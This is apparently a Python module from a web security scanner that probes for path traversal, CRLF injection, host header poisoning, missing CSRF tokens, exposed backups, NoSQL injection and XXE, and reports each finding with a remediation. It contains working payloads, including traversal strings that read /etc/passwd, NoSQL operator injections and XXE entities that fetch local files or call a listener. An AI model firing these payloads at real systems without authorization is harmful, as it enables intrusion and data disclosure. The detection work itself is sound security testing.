"""Web checks: HTTP methods, path traversal, CRLF, host header, CSRF, backup files, NoSQL and XXE."""

from __future__ import annotations

import html
import random
import re
from urllib.parse import urljoin

from .. import payloads as payload_lib
from ..http import Response
from ..models import Finding
from .analysis import _numbers, _view, not_found, similarity, token
from .base import Check, ScanContext, register
from .errors import new_error
from .insertion import Point, PointCheck, all_points, baseline, describe, point_finding, renamed, send
from .oob import listener_for
from .scan_utils import full_url

TRAVERSAL_PARAM_HINTS = (
    "file", "path", "page", "template", "doc", "download", "image", "img",
    "name", "dir", "folder", "lang", "view", "include", "resource", "attachment",
    "load", "read", "report", "log", "style", "theme", "module", "config", "content", "src",
)
PASSWD_RE = re.compile(r"\b(?:root|daemon):[x*!]?:\d+:\d+:")
FILE_MARKERS: tuple[tuple[str, re.Pattern[str]], ...] = (
    # /proc/version can only be read, so it is safe even when the program opens the path for writing.
    ("/proc/version", re.compile(r"Linux version \d+\.\d+[^\n]{0,80}(?:\(|&#)")),
    ("/etc/passwd", PASSWD_RE),
    ("/windows/win.ini", re.compile(r"for 16-bit app support", re.I)),
)
_WRITES = re.compile(r"save|output|export|dest|upload|write|target", re.I)
CRLF_MARKER = "ombh-crlf-yes"
EVIL_HOST = "evil.ombh.invalid"
DANGEROUS_METHODS = ("PUT", "DELETE", "PATCH", "CONNECT")

BACKUP_PATHS = [
    ("/backup.sql", "SQL backup dump exposed", "critical", "CWE-530", ("insert into", "create table")),
    ("/db.sql", "SQL backup dump exposed", "critical", "CWE-530", ("insert into", "create table")),
    ("/dump.sql", "SQL backup dump exposed", "critical", "CWE-530", ("insert into", "create table")),
    ("/database.sql", "SQL backup dump exposed", "critical", "CWE-530", ("insert into", "create table")),
    ("/backup.zip", "Backup archive exposed", "high", "CWE-530", ("pk\x03\x04",)),
    ("/site.zip", "Backup archive exposed", "high", "CWE-530", ("pk\x03\x04",)),
    ("/index.php.bak", "Source backup file exposed", "high", "CWE-530", ("<?php",)),
    ("/config.php.bak", "Configuration backup file exposed", "high", "CWE-530", ("<?php", "password", "db_")),
    ("/web.config", "IIS configuration exposed", "high", "CWE-538", ("<configuration",)),
    ("/composer.json", "Composer manifest exposed", "low", "CWE-200", ('"require"', '"name"')),
    ("/package.json", "Package manifest exposed", "info", "CWE-200", ('"dependencies"', '"name"')),
    ("/.git/config", "Git configuration exposed", "high", "CWE-527", ("[core]",)),
    ("/Dockerfile", "Dockerfile exposed", "medium", "CWE-538", ("from ",)),
    ("/.svn/entries", "Subversion metadata exposed", "high", "CWE-527", ("svn",)),
]
CSRF_FIELD_HINTS = ("csrf", "xsrf", "token", "authenticity", "_token", "requestverificationtoken")


@register
class HttpMethodsCheck(Check):
    name = "http_methods"
    bug_class = "misconfig.http_methods"
    risk = "active"
    description = "TRACE and dangerous HTTP methods enabled on the target"

    def run(self, ctx: ScanContext) -> list[Finding]:
        findings: list[Finding] = []
        opts = ctx.client.request("OPTIONS", ctx.base_url)
        allow = opts.header("allow")
        methods = {m.strip().upper() for m in allow.split(",") if m.strip()}
        if "TRACE" in methods or not allow:
            trace = ctx.client.request("TRACE", ctx.base_url, headers={"X-Ombh-Trace": "ombh-trace-marker"})
            if trace.status == 200 and "ombh-trace-marker" in trace.body:
                findings.append(
                    Finding(
                        title="HTTP TRACE method enabled (Cross-Site Tracing)",
                        bug_class="misconfig.trace_enabled",
                        severity="medium",
                        url=ctx.base_url,
                        method="TRACE",
                        confidence="confirmed",
                        description="The server echoes the request in the TRACE response, enabling XST and cookie theft in legacy browsers.",
                        remediation="Disable the TRACE method at the web server or reverse proxy.",
                        cwe="CWE-693",
                        evidence=[trace.evidence()],
                        tags=["misconfig", "http_methods"],
                    )
                )
        dangerous = sorted(methods & set(DANGEROUS_METHODS))
        if dangerous:
            findings.append(
                Finding(
                    title=f"Dangerous HTTP methods advertised: {', '.join(dangerous)}",
                    bug_class="misconfig.dangerous_methods",
                    severity="low",
                    url=ctx.base_url,
                    method="OPTIONS",
                    parameter="Allow",
                    confidence="likely",
                    description=f"OPTIONS returned Allow: {allow}.",
                    impact="Unneeded write methods expand the attack surface if access control is weak.",
                    remediation="Restrict allowed methods per route and disable unused verbs at the edge.",
                    cwe="CWE-650",
                    evidence=[opts.evidence()],
                    tags=["misconfig", "http_methods"],
                )
            )
        return findings


@register
class PathTraversalCheck(PointCheck):
    name = "path_traversal"
    bug_class = "injection.path_traversal"
    risk = "active"
    description = "Path traversal and local file inclusion: reads a harmless system file, or shows that the server tells existing from missing paths"

    def _hinted(self, ctx: ScanContext, point: Point) -> bool:
        low = point.name.lower()
        return (
            ctx.deep
            or point.name in (ctx.recipe.get("path_traversal_params") or [])
            or any(h in low for h in TRAVERSAL_PARAM_HINTS)
            or re.search(r"[/\\]|\.[A-Za-z0-9]{1,5}$", point.value) is not None
        )

    def wants(self, ctx: ScanContext, point: Point) -> bool:
        return self._hinted(ctx, point) or not ctx.quick

    def probe(self, ctx: ScanContext, point: Point) -> Finding | None:
        base = baseline(ctx, point)
        if base.status == 0:
            return None
        hinted = self._hinted(ctx, point)
        for payload in self._payloads(ctx, point, hinted):
            resp = send(ctx, point, payload)
            text = html.unescape(resp.body)
            for target, marker in FILE_MARKERS:
                if marker.search(text) and not marker.search(html.unescape(base.body)):
                    return self._finding(
                        point, "critical", "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
                        f"Payload {describe(payload)} returned the contents of {target}.",
                        "Disclosure of arbitrary server files, source code and secrets.",
                        [base.evidence("original value"), resp.evidence(f"payload: {payload}")], "content",
                    )
        return None if ctx.quick else self._exists(ctx, point)

    @staticmethod
    def _payloads(ctx: ScanContext, point: Point, hinted: bool) -> list[str]:
        up = "../" * 10
        folder = point.value.rsplit("/", 1)[0] + "/" if "/" in point.value and "://" not in point.value else ""
        ext = re.search(r"\.[A-Za-z0-9]{1,5}$", point.value)
        out = [f"{up}proc/version", "/proc/version"]
        may_write = _WRITES.search(point.name) or point.ep.method in ("PUT", "PATCH", "DELETE")
        if not hinted:
            return out[:1]
        out += [f"{folder}{up}proc/version"] if folder else []
        out += [f"{up}proc/version\x00{ext.group()}"] if ext else []
        out += ["....//" * 10 + "proc/version", "..%2f" * 10 + "proc%2fversion", "file:///proc/version", "php://filter/resource=/proc/version"]
        if not may_write:
            out += payload_lib.get_payloads("path_traversal", limit=None if ctx.deep else 9)
        return out

    def _exists(self, ctx: ScanContext, point: Point) -> Finding | None:
        """All names are below /proc, where nobody can create or change these entries, so nothing happens if the program opens them for writing."""
        return self._differs(ctx, point, "folder", ("proc/sys", "proc/net", "proc/bus")) or self._differs(ctx, point, "file", ("proc/version", "proc/uptime", "proc/loadavg"))

    def _differs(self, ctx: ScanContext, point: Point, kind: str, names: tuple[str, ...]) -> Finding | None:
        up = "../" * 12
        there, gone, shown = [], [], []
        for name in names:
            missing = f"proc/{token('p')}"  # same beginning, so a program that only repeats part of the text gives equal answers
            yes, no = send(ctx, point, f"{up}{name}"), send(ctx, point, f"{up}{missing}")
            if 0 in (yes.status, no.status) or yes.status in (403, 406, 429):
                return None
            there.append(_view(yes, f"{up}{name}", name, name[5:]))
            gone.append(_view(no, f"{up}{missing}", missing, missing[5:]))
            shown.append((f"existing {kind} /{name}", yes))
            shown.append((f"made-up {kind} /{missing}", no))
            if there[-1] == gone[-1]:
                return None
        if min(similarity(there[0], v) for v in there) < 0.95 or min(similarity(gone[0], v) for v in gone) < 0.95:
            return None
        # The same names below a folder that does not exist: if they still differ, the words matter and not the paths.
        nowhere, word = f"{up}proc/{token('p')}/", token("p")
        real, fake = f"{nowhere}{names[0]}", f"{nowhere}proc/{word}"
        if _view(send(ctx, point, real), real, names[0], names[0][5:]) != _view(send(ctx, point, fake), fake, word):
            return None
        return self._finding(
            point, "high", "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
            f"Paths that climb out of the application folder are opened: the answer for {kind}s that exist on the server "
            f"differs from the answer for made-up {kind}s, three times in a row.",
            "An attacker can find out which files exist and, depending on what the program does with the path, read or overwrite them.",
            [r.evidence(note) for note, r in shown[:4]], "existence",
        )

    def _finding(self, point: Point, severity: str, vector: str, proof: str, impact: str, evidence: list, kind: str) -> Finding:
        return point_finding(
            point,
            title="Path traversal / local file inclusion" if kind == "content" else "Path traversal (blind)",
            bug_class=self.bug_class,
            severity=severity,
            confidence="confirmed",
            description=proof,
            impact=impact,
            remediation="Resolve paths against a fixed base directory, reject '..' and use an allowlist of file identifiers.",
            cwe="CWE-22",
            cvss_vector=vector,
            evidence=evidence,
            tags=["lfi", "path_traversal", kind],
        )


@register
class CrlfInjectionCheck(PointCheck):
    name = "crlf_injection"
    bug_class = "injection.crlf"
    risk = "active"
    kinds = ("query", "form", "json", "path", "cookie")
    description = "CRLF injection into response headers"

    def probe(self, ctx: ScanContext, point: Point) -> Finding | None:
        line = f"X-Ombh-Injected: {CRLF_MARKER}"
        payloads = [f"{point.value}\r\n{line}", f"{point.value}\n{line}", f"{point.value}%0d%0a{line}"]
        if ctx.deep:
            payloads += [f"{point.value}\u560d\u560a{line}", *payload_lib.get_payloads("crlf")]
        for payload in payloads:
            resp = send(ctx, point, payload)
            if CRLF_MARKER not in resp.header("x-ombh-injected"):
                continue
            return point_finding(
                point,
                title="CRLF / HTTP header injection",
                bug_class=self.bug_class,
                severity="high",
                confidence="confirmed",
                description=f"A line break in {point.label} added a new response header (X-Ombh-Injected).",
                impact="Response splitting, cache poisoning, XSS and session fixation.",
                remediation="Reject control characters in inputs used in headers and use framework header APIs.",
                cwe="CWE-93",
                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
                evidence=[baseline(ctx, point).evidence("original value"), resp.evidence(f"payload: {payload!r}")],
                tags=["crlf", "injection"],
            )
        return None


@register
class HostHeaderInjectionCheck(Check):
    name = "host_header"
    bug_class = "misconfig.host_header_injection"
    risk = "active"
    description = "Host / X-Forwarded-Host reflection enabling password-reset poisoning"

    def run(self, ctx: ScanContext) -> list[Finding]:
        findings: list[Finding] = []
        baseline = ctx.client.get(ctx.base_url)
        if baseline.status == 0 or EVIL_HOST in baseline.body:
            return findings
        probes = [
            ("X-Forwarded-Host", {"X-Forwarded-Host": EVIL_HOST}),
            ("Host", {"Host": EVIL_HOST}),
            ("Forwarded", {"Forwarded": f"host={EVIL_HOST}"}),
        ]
        for label, headers in probes:
            resp = ctx.client.get(ctx.base_url, headers=headers)
            if resp.status != 0 and EVIL_HOST in resp.body:
                findings.append(
                    Finding(
                        title=f"Host header injection via {label} reflected in response",
                        bug_class=self.bug_class,
                        severity="medium",
                        url=resp.url,
                        method="GET",
                        parameter=label,
                        confidence="confirmed",
                        description=f"Supplying {label}: {EVIL_HOST} caused the attacker host to appear in the response body.",
                        impact="Cache poisoning and password-reset link poisoning that can lead to account takeover.",
                        remediation="Use a configured canonical host; ignore client-supplied Host/X-Forwarded-* headers for URL generation.",
                        cwe="CWE-644",
                        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
                        evidence=[baseline.evidence("baseline"), resp.evidence(f"{label}: {EVIL_HOST}")],
                        tags=["host_header", "misconfig"],
                    )
                )
                break
        return findings


@register
class CsrfCheck(Check):
    name = "csrf"
    bug_class = "csrf.missing_token"
    risk = "safe"
    description = "State-changing forms without anti-CSRF tokens"

    def run(self, ctx: ScanContext) -> list[Finding]:
        findings: list[Finding] = []
        seen: set[str] = set()
        for form in ctx.discovery.forms[:20]:
            if (form.get("method") or "GET").upper() != "POST":
                continue
            url = form.get("url") or ""
            if not url or url in seen:
                continue
            seen.add(url)
            names = [str(i.get("name", "")).lower() for i in form.get("inputs", [])]
            if any(any(h in name for h in CSRF_FIELD_HINTS) for name in names):
                continue
            findings.append(
                Finding(
                    title=f"POST form without anti-CSRF token: {url}",
                    bug_class=self.bug_class,
                    severity="medium",
                    url=url,
                    method="POST",
                    parameter=",".join(names),
                    confidence="likely",
                    description=(
                        f"Form at {url} submits via POST with fields {names} and no csrf/xsrf/token field. "
                        "If the session cookie is sent automatically and SameSite is not Lax/Strict, cross-site requests are accepted."
                    ),
                    impact="An attacker site can submit state-changing requests as the logged-in victim.",
                    remediation="Require a per-session CSRF token on state-changing forms and set SameSite=Lax/Strict cookies.",
                    cwe="CWE-352",
                    cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:L/A:N",
                    evidence=[{"notes": f"form fields: {names}"}],
                    tags=["csrf"],
                )
            )
        return findings


@register
class BackupFilesCheck(Check):
    name = "backup_files"
    bug_class = "exposure.backup_file"
    risk = "safe"
    description = "Backup, dump, source and VCS files reachable over HTTP"

    def run(self, ctx: ScanContext) -> list[Finding]:
        origin = ctx.client.origin(ctx.base_url)
        findings: list[Finding] = []
        for path, title, severity, cwe, markers in BACKUP_PATHS:
            url = urljoin(origin + "/", path.lstrip("/"))
            resp = ctx.client.get(url)
            if resp.status != 200:
                continue
            ctype = resp.header("content-type").lower()
            if "html" in ctype and "<html" in resp.body.lower():
                continue
            body_low = resp.body.lower()
            if not any(m in body_low for m in markers) or not_found(ctx).is_missing(resp):
                continue
            findings.append(
                Finding(
                    title=title,
                    bug_class=self.bug_class,
                    severity=severity,
                    url=url,
                    method="GET",
                    confidence="confirmed",
                    description=f"{path} returned HTTP 200 with backup/configuration content.",
                    impact="Source code, credentials or full database dumps can be downloaded without authentication.",
                    remediation="Remove backup files from web roots and block common backup extensions at the proxy.",
                    cwe=cwe,
                    evidence=[resp.evidence()],
                    tags=["exposure", "backup"],
                )
            )
        return findings


@register
class NoSqlInjectionCheck(PointCheck):
    name = "nosqli"
    bug_class = "injection.nosql"
    risk = "active"
    kinds = ("query", "form", "json", "path", "cookie", "header")
    description = "NoSQL injection: query errors, MongoDB operators such as $ne, and JavaScript conditions"

    def probe(self, ctx: ScanContext, point: Point) -> Finding | None:
        base = baseline(ctx, point)
        if base.status == 0:
            return None
        return self._errors(ctx, point, base) or self._operators(ctx, point, base) or self._script(ctx, point)

    def _errors(self, ctx: ScanContext, point: Point, base: Response) -> Finding | None:
        for payload in payload_lib.get_payloads("nosql", limit=None if ctx.deep else 8):
            resp = send(ctx, point, payload)
            product, message = new_error("nosql", html.unescape(resp.body).replace(payload, ""), base.body)
            if product:
                return self._finding(point, f"error-based, {product}", f"Payload {describe(payload)} caused a query error: {message[:300]}", [base.evidence("original value"), resp.evidence(f"payload: {payload}")])
        return None

    def _ask(self, ctx: ScanContext, point: Point, operator: str, value: str) -> Response:
        if point.kind == "json":
            return send(ctx, point, {operator: value})  # type: ignore[arg-type]
        return renamed(ctx, point, f"{point.name}[{operator}]", value)

    def _operators(self, ctx: ScanContext, point: Point, base: Response) -> Finding | None:
        """'not equal to nonsense' must match records and 'equal to nonsense' must not, whatever the nonsense is."""
        if point.kind not in ("query", "form", "json"):
            return None
        shown: list[tuple[str, Response]] = []
        views: set[tuple[str, str]] = set()
        for _ in range(3):
            word = token("nq")
            some, none = self._ask(ctx, point, "$ne", word), self._ask(ctx, point, "$eq", word)
            plain = send(ctx, point, word)
            seen = (_view(some, word), _view(none, word))
            if 0 in (some.status, none.status) or seen[0] == seen[1] or some.status >= 400 or seen[1] != _view(plain, word):
                return None
            views.add(seen)
            shown = [(f"{point.name}[$ne]={word}", some), (f"{point.name}[$eq]={word}", none)]
        if len({v[1] for v in views}) != 1:
            return None
        return self._finding(point, "operator injection", "MongoDB operators are accepted: [$ne] returns records while [$eq] with the same made-up word does not", [base.evidence("original value")] + [r.evidence(n) for n, r in shown])

    def _script(self, ctx: ScanContext, point: Point) -> Finding | None:
        views = set()
        for _ in range(3):
            word = token("nq")
            n = random.randint(1000, 8000)
            # typeof makes this valid JavaScript only, so SQL, XPath and shell injection are not mistaken for it.
            ask = [f"{word}'||(typeof {word}=='undefined'&&{n}=={other})||'{word}'=='" for other in (n, n + 7)]
            yes, no = send(ctx, point, ask[0]), send(ctx, point, ask[1])
            pair = tuple(_view(r, a, word, *_numbers(a)) for r, a in ((yes, ask[0]), (no, ask[1])))
            if yes.status != 200 or no.status == 0 or no.status >= 500 or pair[0] == pair[1]:
                return None
            views.add(pair)
        if len(views) != 1:
            return None
        return self._finding(point, "JavaScript condition", "A JavaScript condition inside the value decides which records come back", [yes.evidence("condition is true"), no.evidence("condition is false")])

    def _finding(self, point: Point, kind: str, proof: str, evidence: list) -> Finding:
        return point_finding(
            point,
            title=f"NoSQL injection ({kind})",
            bug_class=self.bug_class,
            severity="high",
            confidence="confirmed",
            description=f"{proof}.",
            impact="Authentication bypass and extraction of arbitrary documents.",
            remediation="Validate and type-cast inputs; never pass raw client objects into query operators.",
            cwe="CWE-943",
            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N",
            evidence=evidence,
            tags=["nosqli"],
        )


def _xml_documents(ctx: ScanContext) -> list[tuple[str, object, str]]:
    """Places that take XML: (label, function that sends a document, finding URL and parameter)."""
    places: list[tuple[str, object, str]] = []
    for raw in (ctx.recipe.get("xxe") or {}).get("endpoints") or []:
        url = full_url(ctx, raw)

        def post(xml: str, url: str = url) -> Response:
            return ctx.client.request("POST", url, raw_body=xml, headers={"Content-Type": "application/xml"})

        places.append((url, post, ""))
    for point in all_points(ctx, ("query", "form", "json", "cookie", "header")):
        if re.match(r"\s*<[?!A-Za-z]", point.value) or re.search(r"xml|soap|saml", point.name, re.I):
            places.append((point.ep.url, lambda xml, point=point: send(ctx, point, xml), point.name))
    return places


@register
class XxeCheck(Check):
    name = "xxe"
    bug_class = "injection.xxe"
    risk = "active"
    description = "XML external entities: internal entity, local file, error message and callback, on XML bodies and XML-looking parameters"

    def run(self, ctx: ScanContext) -> list[Finding]:
        places = _xml_documents(ctx)
        return [f for f in ctx.map(lambda place: self._probe(ctx, *place), places) if f]

    def _probe(self, ctx: ScanContext, url: str, post, parameter: str) -> Finding | None:  # noqa: ANN001
        for path, marker in FILE_MARKERS[:2]:
            for name in ("r", "root"):
                xml = f'<?xml version="1.0"?><!DOCTYPE {name} [<!ENTITY xxe SYSTEM "file://{path}">]><{name}>&xxe;</{name}>'
                resp = post(xml)
                if marker.search(html.unescape(resp.body)):
                    return self._finding(url, parameter, f"An external entity returned the contents of {path}.", [resp.evidence("external entity payload")], True)
                if ctx.quick:
                    break
        listener = listener_for(ctx)
        if listener:
            for shape in ('<!ENTITY oob SYSTEM "{u}">]><r>&oob;</r>', '<!ENTITY % oob SYSTEM "{u}"> %oob;]><r>x</r>'):
                ticket = listener.ticket("xxe")
                resp = post("<!DOCTYPE r [" + shape.replace("{u}", ticket.url))
                hits = listener.wait(ticket, 0.5)
                if hits:
                    return self._finding(url, parameter, f"The XML parser contacted the callback listener: {hits[0]}.", [resp.evidence("callback entity"), {"notes": hits[0]}], True)
        missing = f"/{token('x')}"
        resp = post(f'<!DOCTYPE r [<!ENTITY xxe SYSTEM "file://{missing}">]><r>&xxe;</r>')
        if missing.strip("/") in resp.body and re.search(r"No such file|cannot find|failed to load|FileNotFound|I/O (?:error|warning)", resp.body, re.I):
            return self._finding(url, parameter, "The error message shows that the parser tried to open a local file named in the document.", [resp.evidence("entity that names a missing file")], True)
        half = token("xe")
        resp = post(f'<!DOCTYPE r [<!ENTITY a "{half}">]><r>&a;-&a;</r>')
        if f"{half}-{half}" in resp.body:
            return self._finding(url, parameter, "The parser accepts a DOCTYPE and expands entities defined inside the document.", [resp.evidence("internal entity")], False)
        return None

    def _finding(self, url: str, parameter: str, proof: str, evidence: list, external: bool) -> Finding:
        return Finding(
            title="XML external entity (XXE) injection" if external else "XML entity expansion is enabled",
            bug_class=self.bug_class if external else "misconfig.xml_entity_expansion",
            severity="critical" if external else "low",
            url=url,
            method="POST",
            parameter=parameter,
            confidence="confirmed",
            description=proof,
            impact="Local file disclosure, SSRF and in some parsers remote code execution." if external else "Entity expansion can exhaust memory; external entities may be reachable in other ways.",
            remediation="Disable DTDs and external entities in the XML parser; prefer JSON.",
            cwe="CWE-611" if external else "CWE-776",
            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N" if external else "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L",
            evidence=evidence,
            tags=["xxe"],
        )
